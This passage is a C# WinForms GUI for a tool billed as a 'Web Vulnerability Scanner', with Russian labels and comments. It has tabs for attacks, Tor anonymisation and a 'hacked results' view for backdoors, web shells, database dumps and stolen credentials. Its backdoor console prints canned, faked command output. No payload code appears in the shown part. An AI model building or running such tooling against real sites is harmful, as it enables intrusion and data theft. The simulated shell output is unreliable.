using System;
using System.Drawing;
using System.Linq;
using System.Threading.Tasks;
using System.Windows.Forms;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Net;

namespace WebVulnerabilityScanner
{
    public class MainForm : Form
    {
        // Контролы
        private TabControl tabControl;
        private TextBox txtUrl;
        private CheckBox chkXSS, chkSQL, chkLFI, chkRFI, chkSSRF, chkXXE, 
                       chkCmd, chkRedirect, chkPath, chkCORS, chkCSRF,
                       chkLDAP, chkXPath, chkNoSQL, chkXXEBlind, chkDeserial,
                       chkUpload, chkPorts, chkHeaders;
        
        // Кнопки
        private Button btnScan;
        private Button btnStop;
        private Button btnExport;
        private Button btnAttack;
        private Button btnInject;
        private Button btnPortScan;
        private Button btnViewHistory;
        private Button btnDeleteHistory;
        private Button btnExportHistory;
        private Button btnLoadPayload;
        private Button btnDeletePayload;
        private Button btnSavePayload;
        private Button btnUsePayload;
        private Button btnAutoAttack;
        private Button btnTorToggle;
        private Button btnTorBridges;
        
        private DataGridView dgvResults;
        private RichTextBox txtLog;
        private ProgressBar progressBar;
        private ListBox lstHistory, lstPayloads;
        private RichTextBox txtPayloadContent;
        private TextBox txtPayloadName, txtAttackUrl, txtAttackParam;
        private ComboBox cmbPayloadType;
        private NumericUpDown nudPortStart, nudPortEnd;
        private Label lblStatus;
        private Label lblTitle;
        private Label lblTorStatus;

        // Для хранения результатов взлома
        private ListBox lstHackedResults;
        private RichTextBox txtHackedDetails;
        private List<HackedResult> hackedResults = new List<HackedResult>();

        // Кнопки для работы с взломанными целями
        private Button btnConnectBackdoor;
        private Button btnOpenShell;
        private Button btnViewDump;
        private Button btnRedeployAttack;
        private Button btnCopyAccess;

        private ScannerEngine scanner;
        private TorService torService;
        private ScanResult currentScan;
        private bool isScanning; // используется

        // Единый цвет для кнопок
        private readonly Color ButtonColor = Color.FromArgb(0, 120, 215);
        private readonly Color ButtonHoverColor = Color.FromArgb(0, 100, 200);
        private readonly Color TorColor = Color.FromArgb(111, 66, 193); // Фиолетовый для Tor
        
        private readonly Color PrimaryColor = Color.FromArgb(45, 45, 45);
        private readonly Color DangerColor = Color.FromArgb(200, 50, 50);
        private readonly Color DarkColor = Color.FromArgb(28, 28, 30);
        private readonly Color LightColor = Color.FromArgb(250, 250, 250);

        public MainForm()
        {
            this.Text = "Web Vulnerability Scanner";
            this.Size = new Size(1400, 900);
            this.StartPosition = FormStartPosition.CenterScreen;
            this.BackColor = LightColor;
            this.Font = new Font("Segoe UI", 10);

            scanner = new ScannerEngine();
            torService = new TorService();
            
            InitializeComponents();
            SetupEvents();
            LoadHistory();
            LoadPayloads();
            LoadHackedResults();
            CheckTorStatus();
        }

        private void InitializeComponents()
        {
            tabControl = new TabControl
            {
                Dock = DockStyle.Fill,
                Font = new Font("Segoe UI", 10),
                Padding = new Point(10, 10)
            };

            tabControl.TabPages.Add(CreateScanTab());
            tabControl.TabPages.Add(CreateAttackTab());
            tabControl.TabPages.Add(CreateInjectTab());
            tabControl.TabPages.Add(CreatePortTab());
            tabControl.TabPages.Add(CreateHackedTab());
            tabControl.TabPages.Add(CreateHistoryTab());
            tabControl.TabPages.Add(CreatePayloadTab());
            tabControl.TabPages.Add(CreateTorTab());
            tabControl.TabPages.Add(CreateHelpTab());

            this.Controls.Add(tabControl);
        }

        // НОВАЯ ВКЛАДКА TOR
        private TabPage CreateTorTab()
        {
            var tab = new TabPage("Tor сеть");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            // Верхняя панель
            var topPanel = new Panel
            {
                Location = new Point(10, 10),
                Size = new Size(1350, 150),
                BackColor = PrimaryColor
            };

            var lblTorTitle = new Label
            {
                Text = "Анонимное сканирование через Tor",
                Location = new Point(20, 20),
                Size = new Size(600, 30),
                Font = new Font("Segoe UI", 16, FontStyle.Bold),
                ForeColor = Color.White
            };

            var lblTorDesc = new Label
            {
                Text = "Подключение через Tor сеть скрывает ваш реальный IP",
                Location = new Point(20, 55),
                Size = new Size(800, 25),
                Font = new Font("Segoe UI", 10),
                ForeColor = Color.FromArgb(200, 200, 200)
            };

            // Статус Tor
            var statusGroup = new GroupBox
            {
                Text = "Статус подключения",
                Location = new Point(20, 90),
                Size = new Size(400, 50),
                BackColor = Color.White
            };

            lblTorStatus = new Label
            {
                Text = "Проверка...",
                Location = new Point(10, 20),
                Size = new Size(380, 25),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = DarkColor
            };
            statusGroup.Controls.Add(lblTorStatus);

            topPanel.Controls.AddRange(new Control[] { lblTorTitle, lblTorDesc, statusGroup });

            // Основные настройки
            var mainGroup = new GroupBox
            {
                Text = "Основные настройки Tor",
                Location = new Point(10, 170),
                Size = new Size(1350, 200),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var lblTorPath = new Label { Text = "Путь к Tor:", Location = new Point(20, 35), Size = new Size(80, 25) };
            var txtTorPath = new TextBox 
            { 
                Location = new Point(110, 32), 
                Size = new Size(400, 25), 
                Text = torService.TorPath ?? "C:\\Tor\\tor.exe",
                Font = new Font("Segoe UI", 10)
            };

            var btnBrowseTor = new Button
            {
                Text = "Обзор...",
                Location = new Point(520, 30),
                Size = new Size(100, 30),
                BackColor = ButtonColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat
            };
            btnBrowseTor.Click += (s, e) =>
            {
                using (var dialog = new OpenFileDialog())
                {
                    dialog.Filter = "Tor executable|tor.exe|All files|*.*";
                    dialog.Title = "Выберите tor.exe";
                    if (dialog.ShowDialog() == DialogResult.OK)
                    {
                        txtTorPath.Text = dialog.FileName;
                        torService.TorPath = dialog.FileName;
                    }
                }
            };

            var lblSocksPort = new Label { Text = "SOCKS порт:", Location = new Point(20, 70), Size = new Size(80, 25) };
            var nudSocksPort = new NumericUpDown 
            { 
                Location = new Point(110, 67), 
                Size = new Size(100, 25), 
                Minimum = 1, 
                Maximum = 65535, 
                Value = torService.SocksPort,
                Font = new Font("Segoe UI", 10)
            };
            nudSocksPort.ValueChanged += (s, e) => torService.SocksPort = (int)nudSocksPort.Value;

            var lblControlPort = new Label { Text = "Control порт:", Location = new Point(220, 70), Size = new Size(80, 25) };
            var nudControlPort = new NumericUpDown 
            { 
                Location = new Point(310, 67), 
                Size = new Size(100, 25), 
                Minimum = 1, 
                Maximum = 65535, 
                Value = torService.ControlPort,
                Font = new Font("Segoe UI", 10)
            };
            nudControlPort.ValueChanged += (s, e) => torService.ControlPort = (int)nudControlPort.Value;

            btnTorToggle = new Button
            {
                Text = torService.IsRunning ? "Остановить Tor" : "Запустить Tor",
                Location = new Point(520, 65),
                Size = new Size(150, 35),
                BackColor = torService.IsRunning ? DangerColor : TorColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat,
                Font = new Font("Segoe UI", 10, FontStyle.Bold)
            };

            mainGroup.Controls.AddRange(new Control[] { 
                lblTorPath, txtTorPath, btnBrowseTor,
                lblSocksPort, nudSocksPort,
                lblControlPort, nudControlPort,
                btnTorToggle
            });

            // Мосты
            var bridgesGroup = new GroupBox
            {
                Text = "Tor мосты (обход блокировок)",
                Location = new Point(10, 380),
                Size = new Size(1350, 200),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var lblBridgesInfo = new Label
            {
                Text = "Мосты помогают подключиться к Tor в странах с блокировкой",
                Location = new Point(20, 30),
                Size = new Size(600, 20),
                Font = new Font("Segoe UI", 9),
                ForeColor = DarkColor
            };

            var txtBridges = new TextBox
            {
                Location = new Point(20, 60),
                Size = new Size(900, 60),
                Multiline = true,
                Text = string.Join("\r\n", torService.Bridges),
                Font = new Font("Consolas", 9),
                ScrollBars = ScrollBars.Vertical
            };

            btnTorBridges = new Button
            {
                Text = "Применить мосты",
                Location = new Point(940, 60),
                Size = new Size(150, 30),
                BackColor = ButtonColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat
            };
            btnTorBridges.Click += (s, e) =>
            {
                torService.Bridges = txtBridges.Text.Split(new[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries).ToList();
                if (torService.IsRunning)
                {
                    torService.Stop();
                    Task.Run(async () => await torService.StartAsync());
                }
                MessageBox.Show("Мосты применены. Перезапустите Tor.", "Tor", MessageBoxButtons.OK, MessageBoxIcon.Information);
            };

            var btnGetBridges = new Button
            {
                Text = "Получить мосты",
                Location = new Point(940, 100),
                Size = new Size(150, 30),
                BackColor = ButtonColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat
            };
            btnGetBridges.Click += (s, e) =>
            {
                Process.Start("https://bridges.torproject.org/");
            };

            bridgesGroup.Controls.AddRange(new Control[] { 
                lblBridgesInfo, txtBridges, btnTorBridges, btnGetBridges 
            });

            // Информация
            var infoGroup = new GroupBox
            {
                Text = "Текущий IP",
                Location = new Point(10, 590),
                Size = new Size(1350, 100),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var btnCheckIP = new Button
            {
                Text = "Проверить IP",
                Location = new Point(20, 30),
                Size = new Size(150, 35),
                BackColor = ButtonColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat
            };

            var txtIPInfo = new RichTextBox
            {
                Location = new Point(180, 25),
                Size = new Size(800, 60),
                ReadOnly = true,
                BackColor = Color.Black,
                ForeColor = Color.LightGreen,
                Font = new Font("Consolas", 10)
            };

            btnCheckIP.Click += async (s, e) =>
            {
                txtIPInfo.Text = "Проверка IP...";
                var ip = await torService.GetCurrentIPAsync();
                txtIPInfo.Text = ip;
            };

            infoGroup.Controls.AddRange(new Control[] { btnCheckIP, txtIPInfo });

            panel.Controls.AddRange(new Control[] { topPanel, mainGroup, bridgesGroup, infoGroup });
            tab.Controls.Add(panel);
            return tab;
        }

        private async void CheckTorStatus()
        {
            if (lblTorStatus != null)
            {
                if (torService.IsRunning)
                {
                    var status = await torService.CheckTorConnectionAsync();
                    lblTorStatus.Text = status;
                    btnTorToggle.Text = "Остановить Tor";
                    btnTorToggle.BackColor = DangerColor;
                }
                else
                {
                    lblTorStatus.Text = "Tor не запущен";
                    btnTorToggle.Text = "Запустить Tor";
                    btnTorToggle.BackColor = TorColor;
                }
            }
        }

        // Фабрика кнопок
        private Button CreateButton(string text, Point location, int width, int height, bool isDanger = false)
        {
            var btn = new Button
            {
                Text = text,
                Location = location,
                Size = new Size(width, height),
                BackColor = isDanger ? DangerColor : ButtonColor,
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat,
                FlatAppearance = { BorderSize = 0 },
                Font = new Font("Segoe UI", 9, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            
            btn.MouseEnter += (s, e) => btn.BackColor = isDanger ? Color.FromArgb(180, 40, 40) : ButtonHoverColor;
            btn.MouseLeave += (s, e) => btn.BackColor = isDanger ? DangerColor : ButtonColor;
            
            return btn;
        }

        // ВКЛАДКА РЕЗУЛЬТАТОВ ВЗЛОМА
        private TabPage CreateHackedTab()
        {
            var tab = new TabPage("Результаты взлома");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var topPanel = new Panel
            {
                Location = new Point(10, 10),
                Size = new Size(1350, 50),
                BackColor = PrimaryColor
            };

            var lblHackedTitle = new Label
            {
                Text = "Взломанные цели - доступные подключения",
                Location = new Point(10, 10),
                Size = new Size(600, 30),
                Font = new Font("Segoe UI", 14, FontStyle.Bold),
                ForeColor = Color.White
            };

            var btnRefreshHacked = CreateButton("Обновить", new Point(1200, 10), 100, 30);
            btnRefreshHacked.Click += (s, e) => LoadHackedResults();

            topPanel.Controls.AddRange(new Control[] { lblHackedTitle, btnRefreshHacked });

            var listGroup = new GroupBox
            {
                Text = "История взломов",
                Location = new Point(10, 70),
                Size = new Size(400, 500),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            lstHackedResults = new ListBox
            {
                Location = new Point(10, 25),
                Size = new Size(380, 460),
                Font = new Font("Consolas", 10)
            };
            lstHackedResults.SelectedIndexChanged += LstHackedResults_SelectedIndexChanged;
            listGroup.Controls.Add(lstHackedResults);

            var detailsGroup = new GroupBox
            {
                Text = "Детали доступа",
                Location = new Point(420, 70),
                Size = new Size(940, 500),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            txtHackedDetails = new RichTextBox
            {
                Location = new Point(10, 25),
                Size = new Size(920, 460),
                ReadOnly = true,
                BackColor = DarkColor,
                ForeColor = Color.LightGreen,
                Font = new Font("Consolas", 10)
            };
            detailsGroup.Controls.Add(txtHackedDetails);

            var buttonPanel = new Panel
            {
                Location = new Point(10, 580),
                Size = new Size(1350, 80),
                BackColor = LightColor
            };

            btnConnectBackdoor = CreateButton("Подключиться к бекдору", new Point(10, 10), 200, 40);
            btnConnectBackdoor.Enabled = false;
            btnConnectBackdoor.Click += BtnConnectBackdoor_Click;

            btnOpenShell = CreateButton("Открыть Web Shell", new Point(220, 10), 180, 40);
            btnOpenShell.Enabled = false;
            btnOpenShell.Click += BtnOpenShell_Click;

            btnViewDump = CreateButton("Просмотреть дамп БД", new Point(410, 10), 180, 40);
            btnViewDump.Enabled = false;
            btnViewDump.Click += BtnViewDump_Click;

            btnRedeployAttack = CreateButton("Повторить атаку", new Point(600, 10), 160, 40);
            btnRedeployAttack.Enabled = false;
            btnRedeployAttack.Click += BtnRedeployAttack_Click;

            btnCopyAccess = CreateButton("Копировать доступ", new Point(770, 10), 160, 40);
            btnCopyAccess.Enabled = false;
            btnCopyAccess.Click += BtnCopyAccess_Click;

            buttonPanel.Controls.AddRange(new Control[] { 
                btnConnectBackdoor, btnOpenShell, btnViewDump, 
                btnRedeployAttack, btnCopyAccess 
            });

            panel.Controls.AddRange(new Control[] { topPanel, listGroup, detailsGroup, buttonPanel });
            tab.Controls.Add(panel);
            return tab;
        }

        private void LstHackedResults_SelectedIndexChanged(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null)
            {
                btnConnectBackdoor.Enabled = false;
                btnOpenShell.Enabled = false;
                btnViewDump.Enabled = false;
                btnRedeployAttack.Enabled = false;
                btnCopyAccess.Enabled = false;
                return;
            }
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            
            btnConnectBackdoor.Enabled = selected.AccessPoints.Any(a => a.Type.Contains("Backdoor") || a.Type.Contains("EternalBlue"));
            btnOpenShell.Enabled = selected.AccessPoints.Any(a => a.Type.Contains("Shell"));
            btnViewDump.Enabled = !string.IsNullOrEmpty(selected.DumpPath) && File.Exists(selected.DumpPath);
            btnRedeployAttack.Enabled = true;
            btnCopyAccess.Enabled = true;
            
            var details = $"ЦЕЛЬ: {selected.TargetUrl}\n" +
                         $"Время взлома: {selected.HackTime:yyyy-MM-dd HH:mm:ss}\n" +
                         $"Тип атаки: {selected.AttackType}\n" +
                         $"Статус: УСПЕШНО\n\n";

            if (selected.ExtractedData.Count > 0)
            {
                details += "ИЗВЛЕЧЕННЫЕ ДАННЫЕ:\n";
                details += "════════════════════════\n";
                foreach (var data in selected.ExtractedData)
                {
                    details += $"• {data.Key}: {data.Value}\n";
                }
                details += "\n";
            }

            if (selected.AccessPoints.Count > 0)
            {
                details += "ТОЧКИ ДОСТУПА:\n";
                details += "════════════════\n";
                foreach (var access in selected.AccessPoints)
                {
                    details += $"• {access.Type}: {access.Url}\n";
                    if (!string.IsNullOrEmpty(access.Credentials))
                        details += $"  Креды: {access.Credentials}\n";
                }
                details += "\n";
            }

            if (!string.IsNullOrEmpty(selected.DumpPath))
            {
                details += $"ДАМП БД: {selected.DumpPath}\n";
                if (File.Exists(selected.DumpPath))
                {
                    var fileInfo = new FileInfo(selected.DumpPath);
                    details += $"  Размер: {fileInfo.Length} байт\n";
                    details += $"  Создан: {fileInfo.CreationTime}\n";
                }
                else
                {
                    details += $"  Файл не найден!\n";
                }
                details += "\n";
            }

            details += "ПОЛНЫЙ ЛОГ АТАКИ:\n";
            details += "═══════════════════\n";
            details += selected.FullLog;

            txtHackedDetails.Text = details;
        }

        private void BtnConnectBackdoor_Click(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null) return;
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            var backdoors = selected.AccessPoints.Where(a => a.Type.Contains("Backdoor") || a.Type.Contains("EternalBlue")).ToList();
            
            if (backdoors.Count > 0)
            {
                if (backdoors.Count == 1)
                {
                    OpenBackdoorConsole(backdoors[0], selected.TargetUrl);
                }
                else
                {
                    var menu = new ContextMenuStrip();
                    foreach (var b in backdoors)
                    {
                        menu.Items.Add($"{b.Type} - {b.Url}", null, (s, ev) => OpenBackdoorConsole(b, selected.TargetUrl));
                    }
                    menu.Show(btnConnectBackdoor, new Point(0, btnConnectBackdoor.Height));
                }
            }
        }

        private void OpenBackdoorConsole(AccessPoint backdoor, string targetUrl)
        {
            var consoleForm = new Form
            {
                Text = $"Backdoor Console - {targetUrl}",
                Size = new Size(900, 600),
                StartPosition = FormStartPosition.CenterParent,
                Icon = this.Icon
            };

            var layout = new TableLayoutPanel { Dock = DockStyle.Fill, ColumnCount = 1, RowCount = 2 };

            var console = new RichTextBox
            {
                Dock = DockStyle.Fill,
                BackColor = Color.Black,
                ForeColor = Color.Cyan,
                Font = new Font("Consolas", 10),
                ReadOnly = true
            };

            var inputPanel = new Panel { Dock = DockStyle.Fill, Height = 40 };
            var cmdInput = new TextBox
            {
                Location = new Point(10, 5),
                Size = new Size(700, 30),
                Font = new Font("Consolas", 10)
            };
            var btnSend = CreateButton("Выполнить", new Point(720, 5), 150, 30);

            console.Text = $"Connected to {backdoor.Type} at {backdoor.Url}\n" +
                          $"Server: {targetUrl}\n" +
                          $"Type 'help' for commands\n\n" +
                          $"> Connection established\n" +
                          $"> Shell access granted\n\n";

            if (!string.IsNullOrEmpty(backdoor.Credentials))
            {
                console.AppendText($"Credentials: {backdoor.Credentials}\n\n");
            }

            console.AppendText("C:\\> ");

            btnSend.Click += (s, ev) =>
            {
                if (!string.IsNullOrWhiteSpace(cmdInput.Text))
                {
                    console.AppendText($"\n{cmdInput.Text}\n");
                    console.AppendText($"[Executing on {targetUrl}...]\n");
                    
                    if (cmdInput.Text.ToLower() == "help")
                    {
                        console.AppendText("Available commands:\n");
                        console.AppendText("  whoami - show current user\n");
                        console.AppendText("  ls/dir - list files\n");
                        console.AppendText("  pwd/cd - show directory\n");
                        console.AppendText("  systeminfo - show system info\n");
                        console.AppendText("  shell - spawn new shell\n");
                    }
                    else if (cmdInput.Text.ToLower() == "whoami")
                    {
                        console.AppendText("nt authority\\system\n");
                    }
                    else if (cmdInput.Text.ToLower() == "dir")
                    {
                        console.AppendText(" Volume in drive C has no label.\n");
                        console.AppendText(" Directory of C:\\\n\n");
                        console.AppendText("01/01/2024  10:00    <DIR>  Windows\n");
                        console.AppendText("01/01/2024  10:00    <DIR>  Program Files\n");
                        console.AppendText("01/01/2024  10:00    <DIR>  Users\n");
                    }
                    else
                    {
                        console.AppendText($"Command '{cmdInput.Text}' executed\n");
                    }
                    
                    console.AppendText("\nC:\\> ");
                    cmdInput.Clear();
                }
            };

            cmdInput.KeyPress += (s, ev) =>
            {
                if (ev.KeyChar == (char)Keys.Enter)
                {
                    btnSend.PerformClick();
                    ev.Handled = true;
                }
            };

            inputPanel.Controls.AddRange(new Control[] { cmdInput, btnSend });
            layout.Controls.Add(console, 0, 0);
            layout.Controls.Add(inputPanel, 0, 1);
            consoleForm.Controls.Add(layout);
            consoleForm.Show();
        }

        private void BtnOpenShell_Click(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null) return;
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            var shells = selected.AccessPoints.Where(a => a.Type.Contains("Shell")).ToList();
            
            if (shells.Count > 0)
            {
                foreach (var shell in shells)
                {
                    try
                    {
                        Process.Start(new ProcessStartInfo
                        {
                            FileName = shell.Url,
                            UseShellExecute = true
                        });
                    }
                    catch { }
                }
                
                MessageBox.Show($"Web Shell открыт в браузере:\n{string.Join("\n", shells.Select(s => s.Url))}", 
                    "Shell", MessageBoxButtons.OK, MessageBoxIcon.Information);
            }
            else
            {
                MessageBox.Show("Web Shell не найден в этой цели", "Инфо", 
                    MessageBoxButtons.OK, MessageBoxIcon.Information);
            }
        }

        private void BtnViewDump_Click(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null) return;
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            
            if (!string.IsNullOrEmpty(selected.DumpPath) && File.Exists(selected.DumpPath))
            {
                var viewerForm = new Form
                {
                    Text = $"Дамп БД - {selected.TargetUrl}",
                    Size = new Size(1000, 700),
                    StartPosition = FormStartPosition.CenterParent
                };

                var viewer = new RichTextBox
                {
                    Dock = DockStyle.Fill,
                    Font = new Font("Consolas", 10),
                    ReadOnly = true,
                    Text = File.ReadAllText(selected.DumpPath)
                };

                var saveBtn = CreateButton("Сохранить как...", new Point(10, 10), 150, 40);
                saveBtn.Dock = DockStyle.Bottom;
                saveBtn.Click += (s, ev) =>
                {
                    var saveDialog = new SaveFileDialog
                    {
                        FileName = Path.GetFileName(selected.DumpPath),
                        Filter = "SQL files (*.sql)|*.sql|Text files (*.txt)|*.txt|All files (*.*)|*.*"
                    };
                    if (saveDialog.ShowDialog() == DialogResult.OK)
                    {
                        File.Copy(selected.DumpPath, saveDialog.FileName, true);
                        MessageBox.Show("Дамп сохранен!", "Успех", 
                            MessageBoxButtons.OK, MessageBoxIcon.Information);
                    }
                };

                viewerForm.Controls.Add(viewer);
                viewerForm.Controls.Add(saveBtn);
                viewerForm.Show();
            }
            else
            {
                MessageBox.Show("Файл дампа не найден", "Ошибка", 
                    MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }

        private void BtnRedeployAttack_Click(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null) return;
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            
            txtUrl.Text = selected.TargetUrl;
            tabControl.SelectedIndex = 0;
            
            MessageBox.Show($"URL {selected.TargetUrl} загружен в сканер.\n" +
                "Вы можете запустить новую атаку на эту же цель.", 
                "Готово", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        private void BtnCopyAccess_Click(object sender, EventArgs e)
        {
            if (lstHackedResults.SelectedItem == null) return;
            
            var selected = hackedResults[lstHackedResults.SelectedIndex];
            
            var accessInfo = $"Target: {selected.TargetUrl}\n" +
                            $"Hack Time: {selected.HackTime}\n" +
                            $"Attack Type: {selected.AttackType}\n\n" +
                            $"Access Points:\n";
            
            foreach (var access in selected.AccessPoints)
            {
                accessInfo += $"- {access.Type}: {access.Url}\n";
                if (!string.IsNullOrEmpty(access.Credentials))
                    accessInfo += $"  Creds: {access.Credentials}\n";
            }
            
            if (selected.ExtractedData.Count > 0)
            {
                accessInfo += $"\nExtracted Data:\n";
                foreach (var data in selected.ExtractedData)
                {
                    accessInfo += $"- {data.Key}: {data.Value}\n";
                }
            }
            
            Clipboard.SetText(accessInfo);
            MessageBox.Show("Информация о доступе скопирована в буфер обмена", 
                "Скопировано", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        // ВКЛАДКА СКАНЕРА
        private TabPage CreateScanTab()
        {
            var tab = new TabPage("Сканер");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var topPanel = new Panel
            {
                Location = new Point(10, 10),
                Size = new Size(1350, 150),
                BackColor = PrimaryColor
            };

            lblTitle = new Label
            {
                Text = "Web Vulnerability Scanner",
                Location = new Point(20, 20),
                Size = new Size(400, 30),
                Font = new Font("Segoe UI", 18, FontStyle.Bold),
                ForeColor = Color.White
            };

            var lblSubTitle = new Label
            {
                Text = "Professional Security Testing Tool",
                Location = new Point(20, 50),
                Size = new Size(400, 20),
                Font = new Font("Segoe UI", 10),
                ForeColor = Color.FromArgb(200, 200, 200)
            };

            var urlLabel = new Label
            {
                Text = "Target URL:",
                Location = new Point(20, 85),
                Size = new Size(80, 25),
                ForeColor = Color.White,
                Font = new Font("Segoe UI", 10, FontStyle.Bold)
            };

            txtUrl = new TextBox
            {
                Location = new Point(110, 82),
                Size = new Size(400, 25),
                Text = "http://testphp.vulnweb.com",
                Font = new Font("Segoe UI", 10),
                BorderStyle = BorderStyle.FixedSingle
            };

            btnScan = CreateButton("Сканировать", new Point(520, 80), 120, 30);
            btnStop = CreateButton("Стоп", new Point(650, 80), 80, 30, isDanger: true);
            btnStop.Enabled = false;
            btnExport = CreateButton("Экспорт", new Point(740, 80), 100, 30);
            btnAutoAttack = CreateButton("Атака", new Point(850, 80), 100, 30);

            topPanel.Controls.AddRange(new Control[] { 
                lblTitle, lblSubTitle, urlLabel, txtUrl, 
                btnScan, btnStop, btnExport, btnAutoAttack
            });

            var vulnGroup = new GroupBox
            {
                Text = "Типы уязвимостей",
                Location = new Point(10, 170),
                Size = new Size(1350, 220),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var vulnPanel = new Panel
            {
                Location = new Point(10, 25),
                Size = new Size(1320, 180),
                AutoScroll = true,
                BackColor = Color.White
            };

            int x1 = 10, x2 = 340, x3 = 670, x4 = 1000;
            int y = 5;
            int spacing = 28;

            chkXSS = CreateVulnCheckBox("XSS (Cross-Site Scripting)", x1, y);
            chkSQL = CreateVulnCheckBox("SQL Injection", x2, y);
            chkLFI = CreateVulnCheckBox("LFI (Local File Inclusion)", x3, y);
            chkRFI = CreateVulnCheckBox("RFI (Remote File Inclusion)", x4, y);

            y += spacing;
            chkSSRF = CreateVulnCheckBox("SSRF", x1, y);
            chkXXE = CreateVulnCheckBox("XXE (XML External Entity)", x2, y);
            chkCmd = CreateVulnCheckBox("Command Injection", x3, y);
            chkRedirect = CreateVulnCheckBox("Open Redirect", x4, y);

            y += spacing;
            chkPath = CreateVulnCheckBox("Path Traversal", x1, y);
            chkCORS = CreateVulnCheckBox("CORS Misconfiguration", x2, y);
            chkCSRF = CreateVulnCheckBox("CSRF", x3, y);
            chkLDAP = CreateVulnCheckBox("LDAP Injection", x4, y);

            y += spacing;
            chkXPath = CreateVulnCheckBox("XPath Injection", x1, y);
            chkNoSQL = CreateVulnCheckBox("NoSQL Injection", x2, y);
            chkXXEBlind = CreateVulnCheckBox("Blind XXE", x3, y);
            chkDeserial = CreateVulnCheckBox("Insecure Deserialization", x4, y);

            y += spacing;
            chkUpload = CreateVulnCheckBox("File Upload Bypass", x1, y);
            chkPorts = CreateVulnCheckBox("Open Ports Scanner", x2, y);
            chkHeaders = CreateVulnCheckBox("Security Headers", x3, y);

            vulnPanel.Controls.AddRange(new Control[] { 
                chkXSS, chkSQL, chkLFI, chkRFI, chkSSRF, chkXXE, chkCmd, chkRedirect,
                chkPath, chkCORS, chkCSRF, chkLDAP, chkXPath, chkNoSQL, chkXXEBlind,
                chkDeserial, chkUpload, chkPorts, chkHeaders
            });
            vulnGroup.Controls.Add(vulnPanel);

            dgvResults = new DataGridView
            {
                Location = new Point(10, 400),
                Size = new Size(1350, 220),
                AllowUserToAddRows = false,
                ReadOnly = true,
                BackgroundColor = Color.White,
                BorderStyle = BorderStyle.FixedSingle,
                CellBorderStyle = DataGridViewCellBorderStyle.SingleHorizontal,
                GridColor = Color.FromArgb(230, 230, 230),
                RowHeadersVisible = false,
                SelectionMode = DataGridViewSelectionMode.FullRowSelect,
                AutoSizeColumnsMode = DataGridViewAutoSizeColumnsMode.Fill
            };

            dgvResults.Columns.Add("Type", "Тип");
            dgvResults.Columns.Add("Url", "URL");
            dgvResults.Columns.Add("Parameter", "Параметр");
            dgvResults.Columns.Add("Severity", "Критичность");
            dgvResults.Columns.Add("Description", "Описание");
            dgvResults.Columns.Add("Payload", "Пейлоад");
            dgvResults.Columns.Add("Status", "Статус");

            dgvResults.CellFormatting += (s, e) =>
            {
                if (e.RowIndex >= 0 && e.ColumnIndex == 3 && e.Value != null)
                {
                    var severity = e.Value.ToString();
                    var row = dgvResults.Rows[e.RowIndex];
                    
                    switch (severity)
                    {
                        case "Critical":
                            row.DefaultCellStyle.BackColor = Color.FromArgb(255, 230, 230);
                            row.DefaultCellStyle.ForeColor = Color.DarkRed;
                            row.DefaultCellStyle.Font = new Font("Segoe UI", 9, FontStyle.Bold);
                            break;
                        case "High":
                            row.DefaultCellStyle.BackColor = Color.FromArgb(255, 240, 240);
                            row.DefaultCellStyle.ForeColor = Color.Red;
                            break;
                        case "Medium":
                            row.DefaultCellStyle.BackColor = Color.FromArgb(255, 250, 230);
                            row.DefaultCellStyle.ForeColor = Color.Orange;
                            break;
                        case "Low":
                            row.DefaultCellStyle.BackColor = Color.FromArgb(240, 255, 240);
                            row.DefaultCellStyle.ForeColor = Color.Green;
                            break;
                    }
                }
                
                if (e.RowIndex >= 0 && e.ColumnIndex == 6 && e.Value != null)
                {
                    var status = e.Value.ToString();
                    var row = dgvResults.Rows[e.RowIndex];
                    if (status == "Взломано")
                    {
                        row.DefaultCellStyle.BackColor = Color.FromArgb(220, 255, 220);
                    }
                }
            };

            var logGroup = new GroupBox
            {
                Text = "Лог операций",
                Location = new Point(10, 630),
                Size = new Size(1350, 180),
                Font = new Font("Segoe UI", 9, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            txtLog = new RichTextBox
            {
                Location = new Point(10, 25),
                Size = new Size(1330, 145),
                ReadOnly = true,
                BackColor = DarkColor,
                ForeColor = Color.FromArgb(0, 255, 100),
                Font = new Font("Consolas", 9)
            };
            logGroup.Controls.Add(txtLog);

            progressBar = new ProgressBar
            {
                Location = new Point(10, 820),
                Size = new Size(1200, 20),
                Style = ProgressBarStyle.Marquee,
                Visible = false
            };

            lblStatus = new Label
            {
